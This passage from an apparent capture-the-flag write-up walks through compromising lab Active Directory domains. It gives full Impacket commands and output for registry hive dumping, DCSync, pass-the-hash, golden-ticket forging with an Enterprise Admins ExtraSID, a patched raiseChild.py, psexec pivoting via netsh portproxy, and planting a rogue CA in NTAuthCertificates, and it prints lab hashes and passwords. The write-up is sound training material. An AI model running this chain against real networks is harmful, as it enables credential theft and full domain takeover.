```text
use C$
cd Users
ls
cd Administrator
ls
cd Desktop
ls
cd ..
cd Documents
ls
cd ..
```

The session output:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from smbcmd3.txt
# use C$
 # cd Users
 # ls
 drw-rw-rw-          0  Mon Oct 27 18:44:11 2025 .
drw-rw-rw-          0  Mon Oct 27 18:44:11 2025 ..
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 Administrator
drw-rw-rw-          0  Wed Aug 10 06:42:09 2022 All Users
drw-rw-rw-          0  Mon Oct 27 18:56:29 2025 Default
drw-rw-rw-          0  Wed Aug 10 06:42:09 2022 Default User
-rw-rw-rw-        174  Wed Aug 10 06:42:09 2022 desktop.ini
drw-rw-rw-          0  Wed Aug 10 06:53:02 2022 Public
# cd Administrator
 # ls
 drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 .
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 ..
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 Desktop
# cd Desktop
 # ls
 drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 .
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 ..
-rw-rw-rw-         33  Sun Nov  1 19:40:12 2026 flag.txt
-rw-rw-rw-         89  Sun Nov  1 19:40:22 2026 NOTICE.txt
# cd ..
 # cd Documents
 [-] SMB SessionError: code: 0xc0000034 - STATUS_OBJECT_NAME_NOT_FOUND - The object name is not found.
# ls
 drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 .
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 ..
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 Desktop
# cd ..
```

Then we downloaded the two files:

```bash
KRB5CCNAME='Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache' \
  smbclient.py -k -no-pass -dc-ip 192.168.140.30 \
  'creek.cypher.local/Administrator@creek-fs.creek.cypher.local' \
  < smbget2.txt
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from smbget2.txt
# use C$
 # cd Users\Administrator\Desktop
 # get flag.txt
 # get NOTICE.txt
```

```bash
cat flag.txt
cat NOTICE.txt
```

```text
THM{rbcd_s4u_creek_fs_e9c100ed}
Cypher Creek -- town file services. Administered by Summit Capital Partners (interim).
```

**Flag 4:** `THM{rbcd_s4u_creek_fs_e9c100ed}` — found in `C:\Users\Administrator\Desktop\flag.txt` on `CREEK-FS` (`192.168.140.25`), read through an RBCD S4U2Proxy `cifs` ticket.
---

## Flag 5 — The Town's Keeper (`DC-CREEK`)

### 5.1 Dumping local secrets from `CREEK-FS`

We still had the `cifs` ticket that impersonated `Administrator` on `CREEK-FS`. Using that same ticket, we backed up the local registry hives with Impacket's `reg.py`:

```bash
export KRB5CCNAME='Administrator@cifs_creek-fs.creek.cypher.local@CREEK.CYPHER.LOCAL.ccache'

reg.py -k -no-pass -dc-ip 192.168.140.30 \
  'creek.cypher.local/Administrator@creek-fs.creek.cypher.local' backup
```

Output:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Saved HKLM\SAM to C:\Windows\Temp\SAM.save
[*] Saved HKLM\SYSTEM to C:\Windows\Temp\SYSTEM.save
[*] Saved HKLM\SECURITY to C:\Windows\Temp\SECURITY.save
```

We listed `C:\Windows\Temp` to confirm the three hive files:

```bash
KRB5CCNAME="$KRB5CCNAME" smbclient.py -k -no-pass -dc-ip 192.168.140.30 \
  'creek.cypher.local/Administrator@creek-fs.creek.cypher.local' \
  < smbtmpls.txt
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from smbtmpls.txt
# use C$
 # cd Windows\Temp
 # ls
 drw-rw-rw-          0  Mon Dec 21 17:57:53 2026 .
drw-rw-rw-          0  Mon Dec 21 17:57:53 2026 ..
drw-rw-rw-          0  Wed Sep  7 07:51:05 2022 4adeyski
-rw-rw-rw-      42691  Wed Sep  7 15:58:40 2022 chrome_installer.log
drw-rw-rw-          0  Wed Sep  7 15:58:22 2022 Crashpad
-rw-rw-rw-     210892  Mon Dec 21 16:47:31 2026 MpCmdRun.log
-rw-rw-rw-      35524  Mon Oct 27 18:38:09 2025 MpSigStub.log
-rw-rw-rw-      45056  Mon Dec 21 17:49:26 2026 QlggkpwM.tmp
-rw-rw-rw-      45056  Mon Dec 21 17:57:51 2026 SAM.save
-rw-rw-rw-      28672  Mon Dec 21 17:57:53 2026 SECURITY.save
-rw-rw-rw-        102  Mon Dec 21 16:15:24 2026 silconfig.log
-rw-rw-rw-   17580032  Mon Dec 21 17:57:52 2026 SYSTEM.save
```

We downloaded the hives with `smbclient.py` (`get SAM.save`, `get SYSTEM.save`, `get SECURITY.save`), then parsed them offline with `secretsdump.py`:

```bash
secretsdump.py -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0xcb72962d529be871f1f42128edbabcec
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:94688ba2e2455d02da0245227ce06ee3:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:58f8e0214224aebc2c5f82fb7cb47ca1:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
CREEK\CREEK-FS$:aes256-cts-hmac-sha1-96:18e14873797c776a222fba02d17ce3097915a7677a3912bd39114ffb823b6890
CREEK\CREEK-FS$:aes128-cts-hmac-sha1-96:c425e74be4d61e4ed853e5e96779f11b
CREEK\CREEK-FS$:des-cbc-md5:b0e62c13730e9498
CREEK\CREEK-FS$:plain_password_hex:5a64141d41aa4701fa39e1d17b021d540d7fafa66b3f120fd07c3294b8319e23d74015babc97eaa07e4ce3beccd4dab5c5174dccaa8c92ed23884e282fb6ad1263d5310be15cea9919d75f102667e8775fa29b1e61c641e83bf3a45898b30feab9f64b8bcf7349125970cb62c64acbc18c954cd1d59ee17b8f1be99cd4a65373d1cdcf35ac3c2099278a7e978311f269d0aaad349e6f9d759036f4a1a62ebb175bbc677b9663124563f092d655dcfba47c6e56ec5d760468b8d0e47e61af7e914bf809a531de4e38c3af1fe38d25d2f91b26f98b5f3167d3d0cd24c33b1f27210069a5432a1c300de2c3d32146092c76
CREEK\CREEK-FS$:aad3b435b51404eeaad3b435b51404ee:8c693ecf5161458d2ca99f41525eeeb1:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x4a67da3bcdb091c0569cb2aac97a5b788ed96ab9
dpapi_userkey:0x6f7628689fbf7c7f7bc7c298eae7beabfd0d96a3
...
[*] Cleaning up...
```

The important item is the machine account hash:

```text
CREEK-FS$ NTLM: 8c693ecf5161458d2ca99f41525eeeb1
```

`CREEK-FS$` is a member of `Builtin\Backup Operators` in `creek.cypher.local`. The LDAP dump of the computer object shows this:

```ldif
# CREEK-FS, Computers, creek.cypher.local
dn: CN=CREEK-FS,CN=Computers,DC=creek,DC=cypher,DC=local
objectClass: top
objectClass: person
objectClass: organizationalPerson
objectClass: user
objectClass: computer
cn: CREEK-FS
distinguishedName: CN=CREEK-FS,CN=Computers,DC=creek,DC=cypher,DC=local
memberOf: CN=Backup Operators,CN=Builtin,DC=creek,DC=cypher,DC=local
...
sAMAccountName: CREEK-FS$
```

`Backup Operators` is significant: it grants the account backup rights on `DC-CREEK`. We did not yet have `DC-CREEK` code execution, but we could authenticate to it over SMB using the machine account hash and use Remote Registry.

### 5.2 Reading `DC-CREEK` registry hives with `CREEK-FS$`

Using pass-the-hash as `CREEK-FS$` (`8c693ecf5161458d2ca99f41525eeeb1`), we backed up the three registry hives on `DC-CREEK` (`192.168.140.30`). The `reg.py` backup action writes the hives to `C:\%LOCALAPPDATA%` on the remote host:

```bash
reg.py -hashes :8c693ecf5161458d2ca99f41525eeeb1 \
  'creek.cypher.local/CREEK-FS$@192.168.140.30' backup
```

Output (three separate backups):

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[!] Cannot check RemoteRegistry status. Triggering start trough named pipe...
[*] Saved HKLM\SYSTEM to C:\%LOCALAPPDATA%\SYSTEM.save
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[!] Cannot check RemoteRegistry status. Triggering start trough named pipe...
[*] Saved HKLM\SECURITY to C:\%LOCALAPPDATA%\SECURITY.save
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[!] Cannot check RemoteRegistry status. Triggering start trough named pipe...
[*] Saved HKLM\SAM to C:\%LOCALAPPDATA%\SAM.save
```

We could list `C:\%LOCALAPPDATA%` as `CREEK-FS$` and verify the files were written there, then downloaded them over SMB:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from smbgethives.txt
# use C$
 # cd Windows\Temp
 # get SAM.save
 # get SECURITY.save
 # get SYSTEM.save
```

The three files copied were `SAM.save`, `SECURITY.save`, and `SYSTEM.save` from `C:\%LOCALAPPDATA%`.

### 5.3 Parsing the DC hives and getting `DC-CREEK$`

We parsed the downloaded hives offline:

```bash
secretsdump.py -sam SAM.save -system SYSTEM.save -security SECURITY.save LOCAL
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Target system bootKey: 0x9b686019d502721b4703460060493799
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:55a73c7bfee8b07d1364acff3d60a5b5:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
CREEK\DC-CREEK$:aes256-cts-hmac-sha1-96:01f4549da640c96b079f3fe8a994f4d7e5759887794d9f9dd348c917f2084b71
CREEK\DC-CREEK$:aes128-cts-hmac-sha1-96:89e350a8ebe591cdf8ae88a0254b4107
CREEK\DC-CREEK$:des-cbc-md5:97d06b4c490df43e
CREEK\DC-CREEK$:plain_password_hex:da49c25dd762eb23b6f7ac95016b838cd11ca78ca3e3b5433c634e7b3df7331826d9bd0d7b9ad2038fc3b612e96c8a9eb9d09706b894b505eb529605b28111af8793416eea94b086397ad3cb62910254d39c759bf59925347d75eec952d49383eb2e071b51c16a734d81ba10dcfcfac97bf1c8d705fb8dd1c7f976476b9c760c0d99ff845f335182df8563adba3694499533b85bc122264d2f1ef8ef1e7b2cda1a51d53642731fc0a5290c7e3f661fc604d676910ebb55dbc9583e3a5129f72778617597b1575db41552f7ba5a6b2bd403b7148d287c1203ee4fa3348c91b42532cd149daae31889ca4e58b9ab2cd1ac
CREEK\DC-CREEK$:aad3b435b51404eeaad3b435b51404ee:c1a986ad81777e48574e2e678769593a:::
[*] DPAPI_SYSTEM
dpapi_machinekey:0x484511ec4056a416a84942e5a0e91109d28ed34b
dpapi_userkey:0x948fb45dfeec467923e17cab07b3c03e65f9d9c8
...
[*] Cleaning up...
```

The domain controller machine account hash is:

```text
DC-CREEK$ NTLM: c1a986ad81777e48574e2e678769593a
```

### 5.4 DCSync via the `DC-CREEK$` machine account

A domain controller machine account is allowed to replicate directory data. We used `secretsdump.py` with `DC-CREEK$`'s NTLM hash against `DC-CREEK` to DCSync the domain:

```bash
secretsdump.py -hashes :c1a986ad81777e48574e2e678769593a -just-dc \
  'creek.cypher.local/DC-CREEK$@192.168.140.30'
```

The beginning of the dump:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9bc27e6124ad522eaf742a1bb2f903cf:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:3e4b9581f7ad1667f07dbd475d694db8:::
creek.cypher.local\james.smith:1138:aad3b435b51404eeaad3b435b51404ee:b41f268de3f7d3ba2133e4b955d15a60:::
creek.cypher.local\mary.johnson:1139:aad3b435b51404eeaad3b435b51404ee:a09b9bb4e170d048c15546b1fcedebf0:::
creek.cypher.local\john.williams:1140:aad3b435b51404eeaad3b435b51404ee:e074baccc71159b9f73672e109804e56:::
...
creek.cypher.local\svc-bkpexec:1249:aad3b435b51404eeaad3b435b51404ee:b1f8b152f38ab0fbbc23279f80715a6a:::
...
DC-CREEK$:1009:aad3b435b51404eeaad3b435b51404ee:c1a986ad81777e48574e2e678769593a:::
...
CREEK-FS$:1257:aad3b435b51404eeaad3b435b51404ee:8c693ecf5161458d2ca99f41525eeeb1:::
...
CKPC01$:6110:aad3b435b51404eeaad3b435b51404ee:c472e66bc99fee09dc4f973eb972eef0:::
...
[*] Kerberos keys grabbed
```

We now had:

* Child-domain `Administrator` NTLM hash: `9bc27e6124ad522eaf742a1bb2f903cf`
* Child-domain `krbtgt` NT hash: `3e4b9581f7ad1667f07dbd475d694db8`

### 5.5 Pass-the-hash to read the flag from `DC-CREEK`

Using the child-domain Administrator hash, we authenticated to `DC-CREEK` over SMB and listed the Administrator desktop:

```bash
smbclient.py -hashes :9bc27e6124ad522eaf742a1bb2f903cf \
  -dc-ip 192.168.140.30 \
  'creek.cypher.local/Administrator@192.168.140.30' \
  < dc-admin-recon.txt
```

The command file:

```text
use C$
cd \Users\Administrator\Desktop
ls
get flag.txt
cd \Users\Administrator
ls
cd \Users
ls
```

Output:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from dc-admin-recon.txt
# use C$
 # cd \Users\Administrator\Desktop
 # ls
 drw-rw-rw-          0  Sat Oct 31 14:06:13 2026 .
drw-rw-rw-          0  Sat Oct 31 14:06:13 2026 ..
-rw-rw-rw-        282  Sat Oct 31 14:06:00 2026 desktop.ini
-rw-rw-rw-        527  Sat Oct 31 14:06:00 2026 EC2 Feedback.website
-rw-rw-rw-        554  Sat Oct 31 14:06:00 2026 EC2 Microsoft Windows Guide.website
-rw-rw-rw-         40  Sun Nov  1 19:40:13 2026 flag.txt
-rw-rw-rw-         97  Sun Nov  1 19:40:22 2026 NOTICE.txt
# get flag.txt
 # cd \Users\Administrator
 # ls
 drw-rw-rw-          0  Sat Oct 31 14:06:14 2026 .
drw-rw-rw-          0  Sat Oct 31 14:06:14 2026 ..
drw-rw-rw-          0  Sat Oct 31 14:06:13 2026 3D Objects
drw-rw-rw-          0  Sat Oct 31 14:06:13 2026 AppData
...
drw-rw-rw-          0  Sat Oct 31 14:06:13 2026 Desktop
...
```

```bash
cat flag.txt
cat NOTICE.txt
```

```text
THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}
Cypher Creek -- town directory services. Under Summit Capital Partners interim administration.
```

**Flag 5:** `THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}` — found in `C:\Users\Administrator\Desktop\flag.txt` on `DC-CREEK` (`192.168.140.30`), after backing up the DC registry hives as `CREEK-FS$` and DCSyncing with the recovered `DC-CREEK$` machine hash.
---

## Flag 6 — The Town's Crown (`DC-CYPHER`)

### 6.1 The trust between the child and parent domains

The LDAP dump from `DC-CREEK` showed that `creek.cypher.local` is a child domain in a forest whose parent is `cypher.local`, hosted on `DC-CYPHER` (`192.168.140.31`). After the DCSync in Flag 5 we held:

* Child domain `Administrator` NTLM: `9bc27e6124ad522eaf742a1bb2f903cf`
* Child domain `krbtgt` NTLM: `3e4b9581f7ad1667f07dbd475d694db8`
* Child domain SID: `S-1-5-21-1606530578-1545774267-4242070269`
* Parent domain `cypher.local` SID: `S-1-5-21-2486023134-1966250817-35160293`
* Parent domain Enterprise Admins RID: `519`

Because the child `krbtgt` key was known, we could forge a Kerberos golden ticket for the child domain and add an ExtraSID for the parent domain's `Enterprise Admins` group. `raiseChild.py` normally automates this from child Administrator credentials, but its built-in golden-ticket request was rejected by the child KDC when supplied hashes rather than an interactive TGT. We therefore split the operation: forge the ticket with `ticketer.py`, then use a small patched copy of `raiseChild.py` that reads the pre-forged cached TGT from `KRB5CCNAME` instead of trying to build it again.

### 6.2 Forging the child `krbtgt` golden ticket with a parent Enterprise Admins ExtraSID

```bash
ticketer.py \
  -nthash 3e4b9581f7ad1667f07dbd475d694db8 \
  -domain creek.cypher.local \
  -domain-sid S-1-5-21-1606530578-1545774267-4242070269 \
  -extra-sid S-1-5-21-2486023134-1966250817-35160293-519 \
  Administrator
```

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for creek.cypher.local/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncAsRepPart
[*] Signing/Encrypting final ticket
[*] 	EncTicketPart
[*] 	EncASRepPart
[*] Saving/Updating ticket in Administrator.ccache
```

The resulting `Administrator.ccache` is a child-realm TGT for `Administrator` carrying the parent `Enterprise Admins` SID as an ExtraSID.

### 6.3 Using the forged TGT with a patched `raiseChild.py`

The patch to `raiseChild.py` replaces the block that requests the child krbtgt credentials and builds its own golden ticket with code that loads the cached TGT:

```python
        # 4/5) PATCHED: load a pre-forged golden TGT (ticketer) instead of AS-REQ + makeGolden
        TGT = {}
        TGS = {}
        from impacket.krb5.ccache import CCache
        _d, _, cachedTGT, _ = CCache.parseFile(childName)
        if cachedTGT is None:
            raise Exception('No cached TGT found for %s' % childName)
        TGT['KDC_REP'] = cachedTGT['KDC_REP']
        TGT['cipher'] = cachedTGT['cipher']
        TGT['oldSessionKey'] = cachedTGT['sessionKey']
        TGT['sessionKey'] = cachedTGT['sessionKey']
```

The rest of `raiseChild.py` then uses that golden ticket to authenticate across the forest trust and DCSync the parent domain. We ran:

```bash
export KRB5CCNAME="$PWD/Administrator.ccache"
python3 raiseChild2.py -target-exec 192.168.140.31 creek.cypher.local/Administrator
```

Output:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[+] Impacket Library Installation Path: /usr/lib/python3.14/site-packages/impacket
[+] Calling NRPC DsrGetDcNameEx()
[*] Raising child domain creek.cypher.local
[*] Forest FQDN is: cypher.local
[*] Raising creek.cypher.local to cypher.local
[+] Calling LSAT hLsarQueryInformationPolicy2()
[*] cypher.local Enterprise Admin SID is: S-1-5-21-2486023134-1966250817-35160293-519
[+] Using Kerberos Cache: /tmp/sq10/Administrator.ccache
[+] Returning cached credential for KRBTGT/CREEK.CYPHER.LOCAL@CREEK.CYPHER.LOCAL
[+] Using TGT from cache
[+] Username retrieved from CCache: Administrator
[*] Getting credentials for cypher.local
[+] 192.168.140.31 is DC-CYPHER.cypher.local
[+] Trying to connect to KDC at CREEK.CYPHER.LOCAL:88
[+] Trying to connect to KDC at CYPHER.LOCAL:88
[+] Decrypting hash for user: CN=krbtgt,CN=Users,DC=cypher,DC=local
cypher.local/krbtgt:502:aad3b435b51404eeaad3b435b51404ee:1323b77a285191800321d5c26e659eee:::
cypher.local/krbtgt:aes256-cts-hmac-sha1-96s:082e2aff7f9985b592fdc9a4edf6bed5d68cc21d4553c6bcf74795a363f989a0
cypher.local/krbtgt:aes128-cts-hmac-sha1-96s:f79061db444143210dd455c49a4b0256
[*] Target User account name is Administrator
[+] 192.168.140.31 is DC-CYPHER.cypher.local
[+] Trying to connect to KDC at CREEK.CYPHER.LOCAL:88
[+] Trying to connect to KDC at CYPHER.LOCAL:88
[+] Decrypting hash for user: CN=Administrator,CN=Users,DC=cypher,DC=local
cypher.local/Administrator:500:aad3b435b51404eeaad3b435b51404ee:2ccd054fbe37cbe09caa60a88351bac6:::
cypher.local/Administrator:aes256-cts-hmac-sha1-96s:e1718d121f99e81613df35376694426f709a6c5207a150a56be3595d68b06290
cypher.local/Administrator:aes128-cts-hmac-sha1-96s:688d1affba9d0945942b4f5b968d7c29
```

We now had the parent `cypher.local` domain credentials:

```text
cypher.local\Administrator NTLM: 2ccd054fbe37cbe09caa60a88351bac6
cypher.local\krbtgt NTLM:        1323b77a285191800321d5c26e659eee
```

`DC-CYPHER` is also reachable locally on port 445 once we use the SMB relay through the child DC (see the relay setup below); in the earlier stage the parent DC was reached at `192.168.140.31:445` through the tunnel.

### 6.4 Reading the flag from `DC-CYPHER`

We authenticated to `DC-CYPHER` as the parent-domain Administrator via pass-the-hash and listed the desktop:

```bash
smbclient.py -hashes :2ccd054fbe37cbe09caa60a88351bac6 \
  'cypher.local/Administrator@192.168.140.31' \
  < dc-cypher-recon.txt
```

The command file:

```text
use C$
cd \Users\Administrator\Desktop
ls
get flag.txt
get NOTICE.txt
```

Output:

```text
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Executing commands from dc-cypher-recon.txt
# use C$
 # cd \Users\Administrator\Desktop
 # ls
 drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 .
drw-rw-rw-          0  Sat Oct 31 18:22:42 2026 ..
-rw-rw-rw-         38  Sun Nov  1 19:40:13 2026 flag.txt
-rw-rw-rw-         97  Sun Nov  1 19:40:22 2026 NOTICE.txt
# get flag.txt
 # get NOTICE.txt
```

```bash
cat flag.txt
cat NOTICE.txt
```

```text
THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}
Cypher Creek -- crown / parent directory services. Administered directly by A. I. Tibet.
```

**Flag 6:** `THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}` — found in `C:\Users\Administrator\Desktop\flag.txt` on `DC-CYPHER` (`192.168.140.31`), after forging a child-domain golden ticket with the parent Enterprise Admins ExtraSID and DCSyncing `cypher.local`.
---

## Flag 7 — Andy I. Tibet's Office (`SUMMIT-DC`)

### 7.1 Rebuilding the relay and reaching `ransommit.summit`

After Flag 6 we had full control of `cypher.local` (`Administrator` NTLM `2ccd054fbe37cbe09caa60a88351bac6` and the parent `krbtgt` hashes) and an SMB path to `DC-CYPHER` (`192.168.140.31`) through `creek-gw`. We re-established tunnels from our machine through `creek-gw` to the AD ports on `DC-CYPHER` so we could authenticate to it over SMB, LDAP, Kerberos, and LDAPS. On `DC-CYPHER` itself, we restored a set of `netsh` portproxy entries that forward to `SUMMIT-DC` (`192.168.140.40`):

```bat
@echo off
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=50004 >nul 2>&1
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=50002 >nul 2>&1
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=50000 >nul 2>&1
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=50001 >nul 2>&1
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50004 connectaddress=192.168.140.40 connectport=636
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50002 connectaddress=192.168.140.40 connectport=445
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50000 connectaddress=192.168.140.40 connectport=88
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=50001 connectaddress=192.168.140.40 connectport=389
netsh advfirewall firewall add rule name=SQ10Relay2 dir=in action=allow protocol=TCP localport=50000-50004 >nul 2>&1
netsh interface portproxy show v4tov4 > C:\Windows\Temp\pp2.out 2>&1
echo DONE >> C:\Windows\Temp\pp2.out
```

We uploaded `addpp2.bat` to `DC-CYPHER`'s `C$` share and executed it as `CYPHER\Administrator` using pass-the-hash:

```bash
psexec.py -hashes :2ccd054fbe37cbe09caa60a88351bac6 \
  'cypher.local/Administrator@192.168.140.31' \
  'cmd.exe /c C:\Windows\Temp\addpp2.bat'
```

The portproxy output confirmed the four mappings (`pp2.out`):

```text
Listen on ipv4:             Connect to ipv4:

Address         Port        Address         Port
--------------- ----------  --------------- ----------
0.0.0.0         50000       192.168.140.40  88
0.0.0.0         50001       192.168.140.40  389
0.0.0.0         50002       192.168.140.40  445
0.0.0.0         50004       192.168.140.40  636
```

We also forwarded those ports from `DC-CYPHER` through `creek-gw` to loopback on our attack machine (`127.0.0.1:1389` to `DC-CYPHER:50001`, etc.). That gave us local endpoints for LDAP, STARTTLS, LDAPS, SMB and Kerberos on `SUMMIT-DC`.

### 7.2 Authenticating to the root domain `ransommit.summit`

The two domains, `creek.cypher.local` / `cypher.local` and `ransommit.summit`, are connected by a bidirectional forest trust. The parent-domain Administrator did not directly have privileges in `ransommit.summit`, but we could read its LDAP data through the trust using an ordinary authenticated account. To have a stable non-privileged account for this, we created a normal user `frosty` in `cypher.local` with a known strong password:

```text
cypher.local\frosty : Fr0sty-P@ss-2026!x
```

We then bound to `SUMMIT-DC`'s LDAP service through the relay as `CYPHER\frosty` using NTLM. The PowerShell LDAP enumeration script looked like this:

```powershell
$out='C:\Windows\Temp\summit5ldap.txt'
$base='LDAP://192.168.140.40/DC=ransommit,DC=summit'
$user='CYPHER\frosty'
$pass='Fr0sty-P@ss-2026!x'
'START' | Out-File -FilePath $out -Encoding utf8
try {
  $e=New-Object System.DirectoryServices.DirectoryEntry($base,$user,$pass)
  $s=New-Object System.DirectoryServices.DirectorySearcher($e)
  $s.Filter='(objectClass=user)'; $s.PageSize=500; $s.SearchScope='Subtree'
  $s.PropertiesToLoad.AddRange(@('sAMAccountName','distinguishedName','memberOf','description','servicePrincipalName','userAccountControl','pwdLastSet','objectSid','adminCount','msDS-AllowedToDelegateTo','msDS-AllowedToActOnBehalfOfOtherIdentity','msDS-KeyCredentialLink'))
  $res=$s.FindAll()
  'USERS: ' + $res.Count | Out-File -Append -FilePath $out -Encoding utf8
  foreach($u in $res){
    '===== ' + ($u.Properties['distinguishedname'] -join ',') | Out-File -Append -FilePath $out -Encoding utf8
    foreach($p in $u.Properties.PropertyNames){
      $vals=$u.Properties[$p]; $v=''
      foreach($x in $vals){ if($x -is [byte[]]){ $v += ('[b64:' + [Convert]::ToBase64String($x) + ']') } else { $v += ($x.ToString() + ';') } }
      '  ' + $p + ': ' + $v | Out-File -Append -FilePath $out -Encoding utf8
    }
  }
} catch { 'FAIL-USER ' + $_.Exception.Message | Out-File -Append -FilePath $out -Encoding utf8 }
```

The same script enumerated groups and trusts. The important objects were:

* `CN=CypherCreek PKI Bridge,OU=Tier0,OU=CypherCreek,DC=cypher,DC=local` — samAccountName `svc-pkibridge`. This account belongs to the `PKI-Admins` group and, via inherited ACEs on the `Public Key Services` container, has write-property rights on `NTAuthCertificates`, Certificate Templates, Enrollment Services, Certification Authorities, AIA, CDP, and OID objects.
* `SUMMIT-DC` (`192.168.140.40`) is the forest root domain controller for `ransommit.summit`.
* SMB shares as `CYPHER\frosty` only exposed `SYSVOL`/`NETLOGON` from `ransommit.summit`; the file-system shares were not readable by a regular user.

We reset `svc-pkibridge`'s password on `DC-CYPHER` using the parent Administrator shell:

```bash
psexec.py -hashes :2ccd054fbe37cbe09caa60a88351bac6 \
  'cypher.local/Administrator@192.168.140.31' \
  'net user svc-pkibridge Pk1Br1dge!2026x /domain'
```

We now controlled `CYPHER\svc-pkibridge` with password `Pk1Br1dge!2026x`.

### 7.3 Using `svc-pkibridge` to put a trusted CA into NTAuth

`svc-pkibridge` had write access to the `Public Key Services` container in `ransommit.summit`. We used that to publish a CA certificate into `CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit`, which is the directory object that tells AD which CAs are trusted for client certificate authentication.

On `DC-CYPHER`, running as SYSTEM, we created a self-signed root CA named `SQ10 Root CA` and a client-auth leaf certificate named `CN=Administrator`, then wrote the root certificate into `NTAuthCertificates` as `CYPHER\svc-pkibridge`:

```powershell
$out = 'C:\Windows\Temp\pki4.txt'
$user = 'CYPHER\svc-pkibridge'
$pass = 'Pk1Br1dge!2026x'
$ntauth = 'LDAP://192.168.140.40/CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=ransommit,DC=summit'
'START' | Out-File $out -Encoding utf8

# 1. create CA + leaf
try {
  $ca = New-SelfSignedCertificate -Subject 'CN=SQ10 Root CA' -KeyUsage CertSign, CRLSign, DigitalSignature -KeyExportPolicy Exportable -KeyLength 2048 -KeyAlgorithm RSA -HashAlgorithm SHA256 -CertStoreLocation 'Cert:\LocalMachine\My' -TextExtension @('2.5.29.19={critical}{text}ca=1')
  'CA-THUMB ' + $ca.Thumbprint | Out-File -Append $out -Encoding utf8
  $leaf = New-SelfSignedCertificate -Subject 'CN=Administrator' -Signer $ca -KeyExportPolicy Exportable -KeyLength 2048 -CertStoreLocation 'Cert:\LocalMachine\My' -TextExtension @('2.5.29.37={text}1.3.6.1.5.5.7.3.2,1.3.6.1.4.1.311.20.2.2', '2.5.29.17={text}upn=Administrator@ransommit.summit')
  'LEAF-THUMB ' + $leaf.Thumbprint | Out-File -Append $out -Encoding utf8
} catch { 'CERT-FAIL ' + $_.Exception.Message | Out-File -Append $out -Encoding utf8 }

# 2. append CA cert to summit NTAuthCertificates
try {
  $e = New-Object System.DirectoryServices.DirectoryEntry($ntauth, $user, $pass)
  $vals = $e.Properties['cACertificate']
  $arr = @()
  foreach ($v in $vals) { $arr += ,$v }
  $caB64 = [Convert]::ToBase64String($ca.RawData)
  $have = $false
  foreach ($v in $arr) { if ([Convert]::ToBase64String($v) -eq $caB64) { $have = $true } }
  if (-not $have) { $arr += ,$ca.RawData }
